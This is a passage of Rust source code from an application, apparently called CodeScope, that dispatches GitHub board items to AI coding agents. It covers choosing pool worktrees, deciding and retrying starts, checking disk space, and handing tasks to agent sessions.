        head: Option<&PullRequestHead>,
        claimed: &HashSet<PathBuf>,
        cx: &App,
    ) -> Option<Result<Place, Hold>> {
        let number = item.number?;
        let new_branch = match item.kind {
            ItemKind::PullRequest => head.map(|head| {
                if head.is_cross_repository {
                    fork_branch(number, head)
                } else {
                    head.branch.clone()
                }
            }),
            ItemKind::Issue | ItemKind::Draft => Some(branch_name(number, &item.title)),
        };
        let existing = self
            .dispatch_records(cx)
            .into_iter()
            .find(|(_, _, _, r)| r.board_url == board_url && r.item_id == item.id);
        let parked = existing.as_ref().is_some_and(|(_, path, ..)| path.is_none());
        let (project_id, branch) = match existing {
            Some((project_id, Some(path), branch, _)) => {
                return Some(Ok(Place {
                    create: false,
                    project_id,
                    path,
                    branch: branch.or(new_branch)?,
                    pool: None,
                    parked: false,
                }));
            }
            Some((project_id, None, branch, _)) => (project_id, branch.or(new_branch)?),
            None => {
                let (matched, _) = self.project_of(board_url, item, None).ok()?;
                (matched.project_id.clone(), new_branch?)
            }
        };
        let project = self.current_projects(cx).project(&project_id)?;
        let root = PathBuf::from(project.worktree_root_path());
        let Some(settings) = &project.dispatch.pool else {
            return Some(Ok(Place {
                create: true,
                path: root.join(sanitize_branch_to_folder(&branch)),
                project_id,
                branch,
                pool: None,
                parked,
            }));
        };
        let last = project
            .parked
            .iter()
            .find(|parked| {
                parked.dispatch.board_url == board_url && parked.dispatch.item_id == item.id
            })
            .and_then(|parked| parked.worktree.as_deref());
        let worktrees = self.pool_worktrees(project, &settings.worktrees, claimed, cx);
        let Some((path, pool)) = choose_pool_worktree(&item.id, last, &worktrees) else {
            return Some(Err(Hold::NoFreeWorktree));
        };
        Some(Ok(Place {
            create: true,
            project_id,
            path,
            branch,
            pool: Some(pool),
            parked,
        }))
    }

    /// The worktrees a project names for its dispatches, in its order, each with the branch it
    /// is on. One is free once its folder is there, no start takes it or `claimed` it, no round
    /// of the item that holds it runs, the last poll saw no changes in it, every tab on it is a
    /// free tab of that item's dispatch, and no Claude Code from outside CodeScope runs there.
    fn pool_worktrees(
        &self,
        project: &Project,
        named: &[String],
        claimed: &HashSet<PathBuf>,
        cx: &App,
    ) -> Vec<(PoolWorktree, Option<String>)> {
        let taking = &self.board.dispatch.taking;
        let sidebar = self.sidebar.read(cx);
        let outside = OutsideClaude::now(self, cx);
        named
            .iter()
            .map(|path| {
                let row = project.worktrees.iter().find(|wt| paths_match(&wt.path, path));
                let holder = row.and_then(|wt| wt.dispatch.as_ref());
                let seen = row.filter(|wt| !wt.is_primary).map(|wt| WorktreeSeen {
                    exists: Path::new(&wt.path).join(".git").exists(),
                    taken: claimed
                        .iter()
                        .chain(taking.values())
                        .any(|taken| paths_match(&taken.to_string_lossy(), &wt.path)),
                    round_runs: holder.is_some_and(|record| self.round_runs(record)),
                    changed: sidebar.is_dirty(&wt.path) != Some(false),
                    tabs: self.pool_tabs(Path::new(&wt.path), cx),
                    outside_sessions: outside.in_worktree(&wt.path),
                });
                let facts = PoolWorktree {
                    path: path.clone(),
                    holder: holder.map(|record| record.item_id.clone()),
                    free: seen.is_some_and(|seen| is_free(holder, &seen)),
                };
                (facts, row.and_then(|wt| wt.branch.clone()))
            })
            .collect()
    }

    /// Each tab on `path` with the item whose dispatch opened it, and whether it is free.
    fn pool_tabs(&self, path: &Path, cx: &App) -> Vec<PoolTab> {
        let tabs = self.tabs_on(path);
        let states = self.tab_states(&tabs, path, cx);
        tabs.iter()
            .zip(states)
            .map(|(tab, state)| {
                let typed = tab.terminal.read(cx).typed_since_submit();
                PoolTab {
                    free: tab_free(state, self.turn(tab), typed),
                    ..self.pool_tab(tab, cx)
                }
            })
            .collect()
    }

    /// `tab` as a pool worktree sees it, with the item whose dispatch opened it; not free.
    fn pool_tab(&self, tab: &super::Tab, cx: &App) -> PoolTab {
        let row = self
            .current_projects(cx)
            .projects
            .iter()
            .flat_map(|project| project.sessions.iter())
            .find(|row| row.id == tab.session_id);
        PoolTab {
            item: row.and_then(|row| row.item.clone()),
            session: Some(tab.session_id.clone()),
            free: false,
        }
    }

    /// Who holds the worktree at `path` when it is one a project names for its dispatches, or
    /// one a dispatch took as such: `Some(None)` when nobody does. `None` for any other worktree.
    fn pool_holder_at(&self, path: &Path, cx: &App) -> Option<Option<WorktreeDispatch>> {
        let here = path.to_string_lossy();
        self.current_projects(cx).projects.iter().find_map(|project| {
            let named = project
                .dispatch
                .pool
                .as_ref()
                .is_some_and(|pool| pool.worktrees.iter().any(|named| paths_match(named, &here)));
            let row = project.worktrees.iter().find(|wt| paths_match(&wt.path, &here))?;
            (row.pool.is_some() || named).then(|| row.dispatch.clone())
        })
    }

    /// The tabs on `path` a dispatch may hand a task to, wait for or close: in a pool worktree
    /// only those its holder's dispatch opened.
    pub(super) fn dispatch_tabs(&self, path: &Path, cx: &App) -> Vec<&super::Tab> {
        let tabs = self.tabs_on(path);
        let Some(holder) = self.pool_holder_at(path, cx) else {
            return tabs;
        };
        tabs.into_iter()
            .filter(|tab| {
                let opened = |holder: &WorktreeDispatch| opened_tab(&self.pool_tab(tab, cx), holder);
                holder.as_ref().is_some_and(opened)
            })
            .collect()
    }

    /// Whether the round of `record` may still run: it is starting, or it counts towards the
    /// dispatch limit, or its board isn't read.
    fn round_runs(&self, record: &WorktreeDispatch) -> bool {
        self.board.dispatch.starting.contains_key(&record.item_id)
            || (record.findings.is_none() && self.counts_now(record) != Some(false))
    }

    /// Whether the item of `record` counts towards the dispatch limit; `None` while its board
    /// isn't read.
    fn counts_now(&self, record: &WorktreeDispatch) -> Option<bool> {
        let read = self.board.reads_by_url.get(&record.board_url)?;
        let settings = self.settings.boards.iter().find(|b| b.url == record.board_url)?;
        let board = read.last_good.as_ref()?;
        let change = read.triggers.as_ref().and_then(|t| t.changes.get(&record.content_id));
        let item = board.items.iter().find(|item| item.id == record.item_id);
        Some(item.is_some_and(|item| {
            let mapping = effective_mapping(board, &settings.columns);
            counts_towards_limit(board, &mapping, item, record, change)
        }))
    }

    /// The projects with a remote for `repository`, each with the name of that remote.
    pub(crate) fn projects_with_remote(&self, repository: &str) -> Vec<(&ProjectRemotes, &str)> {
        projects_for_repository(&self.board.dispatch.remotes, repository)
    }

    /// The project that works on `item` of the board at `board_url`, with its remote for the
    /// item's repository: `dispatched`, the project of its dispatch, the user's pick for it or
    /// for its repository on that board, or else the only project with such a remote. `Err`
    /// holds how many projects have one when that leaves none or several.
    pub(crate) fn project_of(
        &self,
        board_url: &str,
        item: &BoardItem,
        dispatched: Option<&str>,
    ) -> Result<(&ProjectRemotes, &str), usize> {
        let repository = item.repository.as_deref().ok_or(0usize)?;
        let state = &self.board.dispatch;
        let for_board = self
            .settings
            .boards
            .iter()
            .find(|b| b.url == board_url)
            .and_then(|b| b.picked_project(repository));
        let for_item = state.project_picked.get(&item.id).map(String::as_str);
        project_for_item(&state.remotes, repository, &[dispatched, for_item, for_board])
    }

    fn running_dispatches(&self, cx: &App) -> usize {
        let on_board = self
            .dispatch_records(cx)
            .iter()
            .filter(|(_, _, _, record)| record.findings.is_none())
            .filter(|(_, _, _, record)| self.counts_now(record) == Some(true))
            .count();
        on_board + self.board.dispatch.starting.len()
    }

    /// Decide every item in a trigger column and start the rounds that are due.
    pub(crate) fn run_dispatch(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        let records = self.dispatch_records(cx);
        let mut running = self.running_dispatches(cx);
        let limit = self.settings.dispatch_limit;
        let now = codescope_core::time::now_iso8601();
        let mut holds = HashMap::new();
        let mut startable = HashMap::new();
        let mut seen = HashSet::new();
        let mut decided = HashSet::new();
        let mut still_moved = HashSet::new();
        let mut starts = Vec::new();
        let mut choices = Vec::new();
        let mut retrying = Vec::new();
        let mut short_of_space: BTreeMap<String, SpaceWait> = BTreeMap::new();
        let mut roomy = HashSet::new();
        let mut claimed = HashSet::new();
        let needed_gb = self.settings.dispatch_free_space_gb;
        let clock = Instant::now();
        let state = &self.board.dispatch;
        for settings in &self.settings.boards {
            let Some(read) = self.board.reads_by_url.get(&settings.url) else {
                continue;
            };
            let (Some(board), Some(triggers)) = (&read.last_good, &read.triggers) else {
                continue;
            };
            let Some(viewer) = self.viewer_on(&settings.url) else {
                continue;
            };
            let mapping = effective_mapping(board, &settings.columns);
            for item in &board.items {
                seen.insert(item.id.clone());
                if state.starting.contains_key(&item.id) {
                    continue;
                }
                let worktree = records
                    .iter()
                    .find(|(_, _, _, r)| r.board_url == settings.url && r.item_id == item.id);
                let record = worktree.map(|(_, _, _, r)| r);
                let change = item.content_id.as_ref().and_then(|id| triggers.changes.get(id));
                let linked = item
                    .content_id
                    .as_ref()
                    .and_then(|id| triggers.linked.get(id))
                    .map_or(&[][..], Vec::as_slice);
                let head = item.content_id.as_ref().and_then(|id| triggers.heads.get(id));
                let moved_in_setup = state.moved_in_setup.get(&item.id);
                let column_id = item.column_id.as_deref();
                if moved_in_setup.is_some_and(|m| m.still_shown(column_id, change)) {
                    still_moved.insert(item.id.clone());
                }
                let dispatches = records.iter().map(|(_, _, branch, r)| (branch.as_deref(), r));
                let opener = opened_by(item, head, dispatches);
                let mover_can_write = change
                    .and_then(|c| mover_to_check(item, c, &viewer.login))
                    .zip(item.repository.as_deref())
                    .and_then(|(login, repository)| {
                        let known = state.access.get(&access_key(repository, login));
                        usable_access(known, Instant::now())
                    });
                let facts = Facts {
                    viewer: &viewer.login,
                    change,
                    mover_can_write,
                    board_added_at: &settings.added_at,
                    remapped_at: &settings.remapped_at,
                    now: &now,
                    projects: self
                        .project_of(&settings.url, item, worktree.map(|(id, ..)| id.as_str()))
                        .map_or_else(|count| count, |_| 1),
                    dispatch: record,
                    pull_request: own_pull_request(record, state.watches.get(&item.id)),
                    linked,
                    branch: worktree.and_then(|(_, _, branch, _)| branch.as_deref()),
                    head,
                    opened_by: opener,
                    fork_confirmed: state.fork_confirmed.get(&item.id).map(String::as_str),
                    started: state.started.get(&item.id).map(String::as_str),
                    running,
                    limit,
                };
                let decision = decide(board, &mapping, item, &facts);
                if decision.is_some() {
                    decided.insert(item.id.clone());
                }
                match decision {
                    None => {}
                    Some(Err(hold)) => {
                        if hold.needs_choice()
                            && let Some(change) = change
                        {
                            choices.push(Choice {
                                board_url: settings.url.clone(),
                                item_id: item.id.clone(),
                                number: item.number,
                                title: item.title.clone(),
                                hold: hold.clone(),
                                moved_at: change.created_at.clone(),
                            });
                        }
                        if let Some(moved_at) = start_offer(board, &mapping, item, &facts) {
                            startable.insert(item.id.clone(), moved_at.to_string());
                        }
                        holds.insert(item.id.clone(), hold);
                    }
                    Some(Ok(round)) => {
                        let Some(change) = change else { continue };
                        if moved_in_setup.is_some_and(|m| m.blocks_start_on(&change.created_at)) {
                            continue;
                        }
                        let failed = state.failed.get(&item.id);
                        if let Some(failed) = failed.filter(|f| f.trigger_at == change.created_at) {
                            if !failed.retry_due(clock) {
                                continue;
                            }
                            retrying.push(item.id.clone());
                        }
                        let place = match self.place_of(&settings.url, item, head, &claimed, cx) {
                            Some(Err(hold)) => {
                                holds.insert(item.id.clone(), hold);
                                continue;
                            }
                            Some(Ok(place)) => place,
                            None => continue,
                        };
                        let place = Some(place);
                        let target = place.as_ref().map(|place| {
                            let agent = self.round_agent_of(&place.project_id, round, cx);
                            let wanted = agent.as_ref().map(|profile| profile.id.as_str());
                            let session = record.and_then(|record| record.session.as_deref());
                            self.handover_target(&place.path, wanted, session, cx)
                        });
                        if let Some(HandoverTarget::Wait(hold)) = target {
                            holds.insert(item.id.clone(), hold);
                            continue;
                        }
                        let free = place
                            .as_ref()
                            .filter(|_| needed_gb > 0)
                            .and_then(|place| self.free_space_at(place, cx));
                        if let Some(free) = free {
                            match space_hold(&free, needed_gb) {
                                None => {
                                    roomy.insert(free.place);
                                }
                                Some(hold) => {
                                    let card = (settings.url.clone(), item.id.clone(), item.number);
                                    short_of_space
                                        .entry(free.place.clone())
                                        .or_insert_with(|| SpaceWait::new(&free))
                                        .cards
                                        .push(card);
                                    holds.insert(item.id.clone(), hold);
                                    continue;
                                }
                            }
                        }
                        let Some(place) = place else { continue };
                        if place.pool.is_some() {
                            claimed.insert(place.path.clone());
                        }
                        running += 1;
                        starts.push(Start {
                            viewer: viewer.clone(),
                            board: board.clone(),
                            board_url: settings.url.clone(),
                            item: item.clone(),
                            head: head.cloned(),
                            round,
                            trigger_at: change.created_at.clone(),
                            place,
                        });
                    }
                }
            }
        }
        let state = &mut self.board.dispatch;
        state.holds.retain(|id, _| !seen.contains(id));
        state.holds.extend(holds);
        state.startable.retain(|id, _| !seen.contains(id));
        state.startable.extend(startable);
        for item_id in &retrying {
            state.failed.remove(item_id);
        }
        state.failed.retain(|id, _| decided.contains(id) || !seen.contains(id));
        let starting = &state.starting;
        state.retried.retain(|id, _| {
            decided.contains(id) || !seen.contains(id) || starting.contains_key(id)
        });
        state.moved_in_setup.retain(|id, _| still_moved.contains(id) || !seen.contains(id));
        let choices = new_choices(&mut state.choices_rung, choices, &seen);
        if needed_gb == 0 {
            state.space_rung.clear();
        }
        let space_waits = new_space_waits(&mut state.space_rung, short_of_space, &roomy);
        for start in starts {
            self.start_dispatch(start, window, cx);
        }
        for choice in choices {
            let (title, detail) = choice_bell(&choice);
            let card = NotificationTarget::BoardItem {
                board_url: choice.board_url,
                item_id: choice.item_id,
            };
            let kind = NotificationKind::SessionWaiting;
            self.ring_away(Attention::NeedsYou, kind, title, detail, Some(card), cx);
        }
        for wait in space_waits {
            let (title, detail) = space_bell(&wait, self.settings.dispatch_free_space_gb);
            let card = wait.cards.into_iter().next().map(|(board_url, item_id, _)| {
                NotificationTarget::BoardItem { board_url, item_id }
            });
            let kind = NotificationKind::SessionWaiting;
            self.ring_away(Attention::NeedsYou, kind, title, detail, card, cx);
        }
    }

    /// The free space a start at `place` has: on the drive of its worktree, or of its repository
    /// when that has less; `None` when neither can be read.
    fn free_space_at(&self, place: &Place, cx: &App) -> Option<FreeSpace> {
        let project = self.current_projects(cx).project(&place.project_id);
        std::iter::once(place.path.clone())
            .chain(project.map(|project| PathBuf::from(&project.path)))
            .filter_map(|path| free_space(&path).ok())
            .min_by_key(|free| free.bytes)
    }

    /// Keep why `start` failed. One that may pass tries again by itself after [`START_RETRY`], at
    /// most [`START_RETRIES`] times a move; the toast tells of the first failure and of the one
    /// nothing tries again after, and `board.log` of each.
    fn fail_dispatch(&mut self, start: &StartOf, failure: StartFailure, cx: &mut Context<Self>) {
        let StartOf { item_id, number, trigger_at, .. } = start;
        let state = &mut self.board.dispatch;
        state.starting.remove(item_id);
        state.setting_up.remove(item_id);
        state.taking.remove(item_id);
        let tries = state
            .retried
            .get(item_id)
            .filter(|(at, _)| at == trigger_at)
            .map_or(0, |(_, tries)| *tries);
        let retry = retry_after(&failure, tries).map(|wait| {
            state.retried.insert(item_id.to_string(), (trigger_at.to_string(), tries + 1));
            (Instant::now() + wait, clock_after(wait))
        });
        let failed = FailedStart {
            trigger_at: trigger_at.to_string(),
            failure,
            retry,
        };
        let told = tries == 0 || failed.retry.is_none();
        let detail = failed.line();
        let logged = failed.logged();
        let log = failed.failure.log.clone();
        state.failed.insert(item_id.to_string(), failed);
        self.log_board_error(BoardError {
            board: &start.board_url,
            number: Some(*number),
            what: &start.failed(),
            message: &logged,
            log: log.as_deref(),
        });
        if told {
            let title = format!("Couldn't start #{number}");
            self.push_toast(ToastKind::Err, title, Some(detail.into()), cx);
        }
        cx.notify();
    }

    /// Forget what the user chose for the start of `item_id`, once it started or was dropped.
    fn forget_start_choices(&mut self, item_id: &str) {
        let state = &mut self.board.dispatch;
        state.readied.remove(item_id);
        state.fork_confirmed.remove(item_id);
        state.started.remove(item_id);
        state.project_picked.remove(item_id);
        state.retried.remove(item_id);
    }

    fn start_dispatch(&mut self, start: Start, window: &mut Window, cx: &mut Context<Self>) {
        let Start {
            viewer,
            board,
            board_url,
            item,
            head,
            round,
            trigger_at,
            place,
        } = start;
        let Some(host) = self.host_for(&board_url) else {
            return;
        };
        let (Some(number), Some(repository), Some(content_id), Some(url)) = (
            item.number,
            item.repository.clone(),
            item.content_id.clone(),
            item.url.clone(),
        ) else {
            return;
        };
        let start_of = StartOf {
            board_url: board_url.clone(),
            item_id: item.id.clone(),
            number,
            round,
            trigger_at: trigger_at.clone(),
        };
        let dispatched = self
            .dispatch_records(cx)
            .into_iter()
            .find(|(_, _, _, r)| r.board_url == board_url && r.item_id == item.id)
            .map(|(project_id, ..)| project_id);
        let matched = self
            .project_of(&board_url, &item, dispatched.as_deref())
            .ok()
            .map(|(project, remote)| {
                let url = project
                    .remotes
                    .iter()
                    .find(|(name, _)| name.as_str() == remote)
                    .map(|(_, url)| url.clone())
                    .unwrap_or_default();
                (project.project_id.clone(), remote.to_string(), url)
            });
        let Some((project_id, remote, remote_url)) = matched else {
            return;
        };
        let Some(project) = self.current_projects(cx).project(&project_id).cloned() else {
            return;
        };
        let mapping = self
            .settings
            .boards
            .iter()
            .find(|b| b.url == board_url)
            .map(|b| effective_mapping(&board, &b.columns))
            .unwrap_or_default();
        let Some(progress_column_id) =
            mapped_column(&board, &mapping, round.progress_role()).map(|c| c.id.clone())
        else {
            return;
        };
        let Some(trigger_column_id) = item.column_id.clone() else {
            return;
        };

        let profile = self.round_agent(&project, round);
        let command = profile.as_ref().and_then(|profile| {
            codescope_core::build_new_session_auto_type(profile)
                .and_then(|launch| launch_with_task(&launch, &task_message(item.kind, number)))
        });
        let (Some(profile), Some(command)) = (profile.clone(), command) else {
            let agent = profile.map_or("The project's agent".to_string(), |p| p.display_name);
            let message = format!(
                "{agent} can't be handed a task yet. Claude Code, Codex, Gemini CLI, Copilot \
                 and Pi can."
            );
            self.fail_dispatch(&start_of, StartFailure::new(message), cx);
            return;
        };

        let Place { create, path, branch, pool, parked, .. } = place;
        let folder = match (&pool, parked) {
            (Some(_), _) => Folder::Pool,
            (None, true) => Folder::Parked,
            (None, false) => Folder::Own,
        };
        let reclaimed = if pool.is_some() {
            let processes = self.tab_processes(&path, cx);
            self.close_tabs_on(&path, window, cx);
            processes
        } else {
            Vec::new()
        };
        if pool.is_some() {
            self.board.dispatch.taking.insert(item.id.clone(), path.clone());
        }
        let pending = if create && pool.is_none() {
            let path = path.to_string_lossy().into_owned();
            let begun = self.sidebar.update(cx, |sidebar, cx| {
                cx.notify();
                sidebar.pending_worktrees_mut().begin(&project_id, &path, &branch)
            });
            match begun {
                Ok(id) => Some(id),
                Err(err) => {
                    let failure = StartFailure::transient(err.to_string());
                    self.fail_dispatch(&start_of, failure, cx);
                    return;
                }
            }
        } else {
            None
        };
        let previous = self
            .dispatch_records(cx)
            .into_iter()
            .map(|(_, _, _, record)| record)
            .find(|r| r.board_url == board_url && r.item_id == item.id);
        let answers_from = previous.as_ref().and_then(|previous| {
            let posted = previous.findings.clone()?;
            let after_research = previous.round == Round::Research && round != Round::Research;
            after_research.then(|| AnswersFrom {
                findings_url: posted.comment_url,
                since: previous.trigger_at.clone(),
            })
        });
        let watch = self.board.dispatch.watches.get(&item.id);
        let open = watch
            .and_then(|w| w.pull_request.as_ref())
            .filter(|pr| pr.state == PullRequestState::Open);
        let posted = previous
            .as_ref()
            .and_then(|previous| previous.pull_request.clone())
            .or_else(|| watch.and_then(|w| w.reported.clone()));
        let pull_request = match item.kind {
            ItemKind::PullRequest => Some(PostedPullRequest {
                number,
                url: url.clone(),
                comment_url: String::new(),
                in_review: false,
                reported_at: None,
            }),
            ItemKind::Issue | ItemKind::Draft => carried_pull_request(round, posted, open),
        };
        let review = (round == Round::Review).then(|| ReviewRound {
            start_head: open.map(|pr| pr.head_oid.clone()),
            ..ReviewRound::default()
        });
        let fork = head
            .as_ref()
            .filter(|head| head.is_cross_repository)
            .map(|head| fork_push(head, &remote_url));
        let mut title = codescope_core::TabTitle::project(project.name.clone());
        title.set_branch(&branch);
        let launch = Launch {
            project_id: project_id.clone(),
            title,
            agent_id: profile.id.clone(),
            command,
        };
        let job = Job {
            host,
            project_id: project_id.clone(),
            repo: PathBuf::from(&project.path),
            path,
            branch,
            remote,
            create,
            folder,
            pool,
            pending,
            record: WorktreeDispatch {
                board_url,
                item_id: item.id.clone(),
                content_id: content_id.clone(),
                kind: item.kind,
                repository,
                number,
                title: item.title.clone(),
                url,
                round,
                trigger_at: trigger_at.clone(),
                agent: Some(profile.id.clone()),
                session: previous
                    .as_ref()
                    .filter(|previous| previous.agent.as_deref() == Some(profile.id.as_str()))
                    .and_then(|previous| previous.session.clone()),
                findings: None,
                pull_request,
                review,
                fork,
                repair: None,
                forwarded: None,
                kept: None,
                linked_at: previous.as_ref().and_then(|p| p.linked_at.clone()),
            },
            assign_to: item.assignees.is_empty().then_some(content_id),
            board,
            trigger_column_id,
            progress_column_id,
            answers_from,
            known_access: fresh_access(&self.board.dispatch.access),
            viewer_login: viewer.login.clone(),
            link_error: None,
            settings: project.dispatch.clone(),
        };
        self.board.dispatch.starting.insert(item.id.clone(), round);
        self.board.dispatch.failed.remove(&item.id);
        self.board.dispatch.moved_in_setup.remove(&item.id);
        cx.notify();

        cx.spawn_in(window, async move |this, cx| {
            cleanup::wait_for_exit(reclaimed, cx).await;
            let (job, created) = cx
                .background_spawn(async move {
                    let created = create_worktree(&job).map_err(|err| StartFailure::of(&err));
                    (job, created)
                })
                .await;
            let Ok(Some(job)) =
                this.update(cx, |this, cx| this.record_worktree_created(job, created, cx))
            else {
                return;
            };
            let set_up = on_own_thread(move || {
                let mut job = job;
                let prepared = set_up_worktree(&mut job)
                    .map_err(|err| StartFailure::of(&err))
                    .and_then(|()| column_now(&job).map_err(StartFailure::new));
                (job, prepared)
            })
            .await;
            let Some((job, prepared)) = set_up else {
                let _ = this.update(cx, |this, cx| {
                    let failure = StartFailure::new("its setup stopped unexpectedly");
                    this.fail_dispatch(&start_of, failure, cx);
                });
                return;
            };
            let Ok(Some(job)) = this.update_in(cx, |this, window, cx| {
                this.record_dispatch_start(job, launch, prepared, window, cx)
            }) else {
                return;
            };
            let (job, board_errors) = cx
                .background_spawn(async move {
                    let errors = claim_on_board(&job, &viewer);
                    (job, errors)
                })
                .await;
            let _ = this.update(cx, |this, cx| {
                this.report_dispatch_start(&job.record, board_errors, cx);
            });
        })
        .detach();
    }

    fn record_worktree_created(
        &mut self,
        mut job: Job,
        created: Result<(), StartFailure>,
        cx: &mut Context<Self>,
    ) -> Option<Job> {
        if let Some(id) = job.pending.take() {
            self.sidebar.update(cx, |sidebar, cx| {
                sidebar.pending_worktrees_mut().finish(id);
                sidebar.note_worktree_edit();
                cx.notify();
            });
        }
        let record = &job.record;
        if let Err(failure) = created {
            self.fail_dispatch(&StartOf::of(record), failure, cx);
            return None;
        }
        if let Some(pool) = &job.pool
            && let Err(err) = self.keep_pool_worktree(&job, pool, cx)
        {
            let failure = StartFailure::new(format!("couldn't keep its pool worktree: {err}"));
            self.fail_dispatch(&StartOf::of(record), failure, cx);
            return None;
        }
        if let Some(why) = self.unwanted_start(record) {
            self.drop_start(record, why, cx);
            return None;
        }
        if job.create {
            self.board.dispatch.setting_up.insert(record.item_id.clone());
            cx.notify();
        }
        Some(job)
    }

    /// Note in `projects.json` that `job` took pool worktree `pool`: the dispatch of the item that
    /// held it is parked, and the row carries its number.
    fn keep_pool_worktree(
        &mut self,
        job: &Job,
        pool: &PoolPlace,
        cx: &mut Context<Self>,
    ) -> Result<(), String> {
        let (project_id, path) = (job.project_id.as_str(), job.path.to_string_lossy());
        let kept = self.edit_projects(
            |config| {
                if let Some(holder_branch) = &pool.holder_branch {
                    park_dispatch(config, project_id, &path, holder_branch);
                }
                Ok(record_pool_worktree(config, project_id, &path, &job.branch, pool.index))
            },
            cx,
        )?;
        kept.then_some(()).ok_or_else(|| "the project is gone".to_string())
    }

    fn unwanted_start(&self, record: &WorktreeDispatch) -> Option<&'static str> {
        let Some(settings) = self.settings.boards.iter().find(|b| b.url == record.board_url) else {
            return Some("Its board was removed.");
        };
        let read = self.board.reads_by_url.get(&record.board_url)?;
        let board = read.last_good.as_ref()?;
        let mapping = effective_mapping(board, &settings.columns);
        let last_move = read.triggers.as_ref().and_then(|t| t.changes.get(&record.content_id));
        let (item_id, round, trigger_at) = (&record.item_id, record.round, &record.trigger_at);
        let wanted = start_still_wanted(board, &mapping, item_id, round, last_move, trigger_at);
        (!wanted).then_some("It moved or closed while its round was being prepared.")
    }

    fn drop_start(
        &mut self,
        record: &WorktreeDispatch,
        why: impl Into<SharedString>,
        cx: &mut Context<Self>,
    ) {
        self.board.dispatch.starting.remove(&record.item_id);
        self.board.dispatch.taking.remove(&record.item_id);
        self.forget_start_choices(&record.item_id);
        let round = record.round.label().to_lowercase();
        let title = format!("Didn't start {round} on #{}", record.number);
        self.push_toast(ToastKind::Info, title, Some(why.into()), cx);
        cx.notify();
    }

    fn leave_moved_in_setup(
        &mut self,
        record: &WorktreeDispatch,
        moved: MovedInSetup,
        cx: &mut Context<Self>,
    ) {
        let why = format!(
            "It was moved to {} while its worktree was set up, so it stays there. The worktree \
             stays for its next move.",
            moved.column_name
        );
        self.board.dispatch.moved_in_setup.insert(record.item_id.clone(), moved);
        self.drop_start(record, why, cx);
    }

    /// Keep the started round on the worktree's row and hand the session its task, while GitHub
    /// still shows the item in its trigger column; the job comes back to be claimed on the board
    /// only once that is saved.
    fn record_dispatch_start(
        &mut self,
        mut job: Job,
        launch: Launch,
        prepared: Result<Option<String>, StartFailure>,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) -> Option<Job> {
        let record = &job.record;
        self.board.dispatch.setting_up.remove(&record.item_id);
        let column_now = match prepared {
            Ok(column_now) => column_now,
            Err(failure) => {
                self.fail_dispatch(&StartOf::of(record), failure, cx);
                return None;
            }
        };
        if let Some(moved) = left_trigger_column(&job, column_now.as_deref()) {
            self.leave_moved_in_setup(record, moved, cx);
            return None;
        }
        if let Some(why) = self.unwanted_start(record) {
            self.drop_start(record, why, cx);
            return None;
        }
        let (agent, session) = (record.agent.as_deref(), record.session.as_deref());
        let project_id = launch.project_id.clone();
        let route = match self.handover_target(&job.path, agent, session, cx) {
            HandoverTarget::Session(reach) => Route::Session(reach),
            HandoverTarget::NewTab => Route::Launch(launch),
            HandoverTarget::Wait(hold) => {
                let state = &mut self.board.dispatch;
                state.starting.remove(&record.item_id);
                state.taking.remove(&record.item_id);
                state.holds.insert(record.item_id.clone(), hold);
                cx.notify();
                return None;
            }
        };
        job.record.session = route.session_or(job.record.session.as_deref());
        let record = &job.record;
        let saved = self.save_record(&project_id, &job.path, &job.branch, record.clone(), cx);
        if let Err(message) = saved {
            let failure = StartFailure::new(message);
            self.fail_dispatch(&StartOf::of(record), failure, cx);
            return None;
        }
        self.board.dispatch.starting.remove(&record.item_id);
        self.board.dispatch.taking.remove(&record.item_id);
        self.forget_start_choices(&record.item_id);
        self.board.dispatch.seen_from_start.insert(round_key(record));
        let task = task_message(record.kind, record.number);
        let reached = self.deliver(&job.path, route, task, window, cx);
        let place = (project_id.as_str(), job.path.as_path(), job.branch.as_str());
        self.note_session(place, &mut job.record, reached, cx);
        cx.notify();
        Some(job)
    }

    fn note_session(
        &mut self,
        (project_id, path, branch): (&str, &Path, &str),
        record: &mut WorktreeDispatch,
        reached: Option<String>,
        cx: &mut Context<Self>,
    ) {
        if let Some(row) = &reached {
            self.mark_tab(row, &record.item_id, cx);
        }
        if reached.is_none() || record.session == reached {
            return;
        }
        record.session = reached;
        if let Err(err) = self.save_record(project_id, path, branch, record.clone(), cx) {
            eprintln!("warning: couldn't keep the session of #{}: {err}", record.number);
        }
    }

    /// Note on the `projects.json` row of a tab that the dispatch of `item_id` reached it, so a
    /// pool worktree counts the tab as that item's.
    fn mark_tab(&mut self, row: &str, item_id: &str, cx: &mut Context<Self>) {
        let marked = self
            .current_projects(cx)
            .projects
            .iter()
            .flat_map(|project| project.sessions.iter())
            .any(|session| session.id == row && session.item.as_deref() == Some(item_id));
        if marked {
            return;
        }
        let edit = |config: &mut ProjectsConfig| Ok(SessionManager::mark_item(config, row, item_id));
        if let Err(err) = self.edit_projects(edit, cx) {
            eprintln!("warning: couldn't note the item of a dispatch tab: {err}");
        }
    }

    fn report_dispatch_start(
        &mut self,
        record: &WorktreeDispatch,
        board_errors: Vec<String>,
        cx: &mut Context<Self>,
    ) {
        let started = format!("{} started on #{}", record.round.label(), record.number);
        if board_errors.is_empty() {
            self.push_toast(ToastKind::Ok, started, Some(record.title.clone().into()), cx);
        } else {
            let what = format!("{started}, but the board isn't up to date");
            for error in &board_errors {
                self.log_item_error((&record.board_url, record.number), &what, error);
            }
            let detail = format!("The board isn't up to date: {}", board_errors.join("; "));
            self.push_toast(ToastKind::Err, started, Some(detail.into()), cx);
        }
        cx.notify();
    }

    /// Give the session on `path` its `message`: typed where its agent waits for a prompt,
    /// resumed with it at the shell its agent left or in its reopened tab, or else launched in a
    /// new tab. A tab it opens starts hidden, and focus stays where it was. The `projects.json`
    /// row of the tab it reached.
    fn deliver(
        &mut self,
        path: &Path,
        route: Route,
        message: String,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) -> Option<String> {
        match route {
            Route::Session(Reach::Type { terminal, row }) => {
                Self::submit_line(&terminal, message, cx);
                Some(row)
            }
            Route::Session(Reach::ResumeIn { terminal, resume }) => {
                let line = launch_with_task(&resume.line, &message)?;
                Self::submit_line(&terminal, line, cx);
                Some(resume.row)
            }
            Route::Session(Reach::Reopen(resume)) => {
                let line = launch_with_task(&resume.line, &message)?;
                self.keeping_focus(window, cx, |this, window, cx| {
                    let row = this.reopen_session_with(resume.row, Some(line), window, cx)?;
                    this.hide_session_tab(&row, window, cx);
                    Some(row)
                })
            }
            Route::Launch(launch) => self.keeping_focus(window, cx, |this, window, cx| {
                let row = this.spawn_tab_in(
                    Some(path.to_path_buf()),
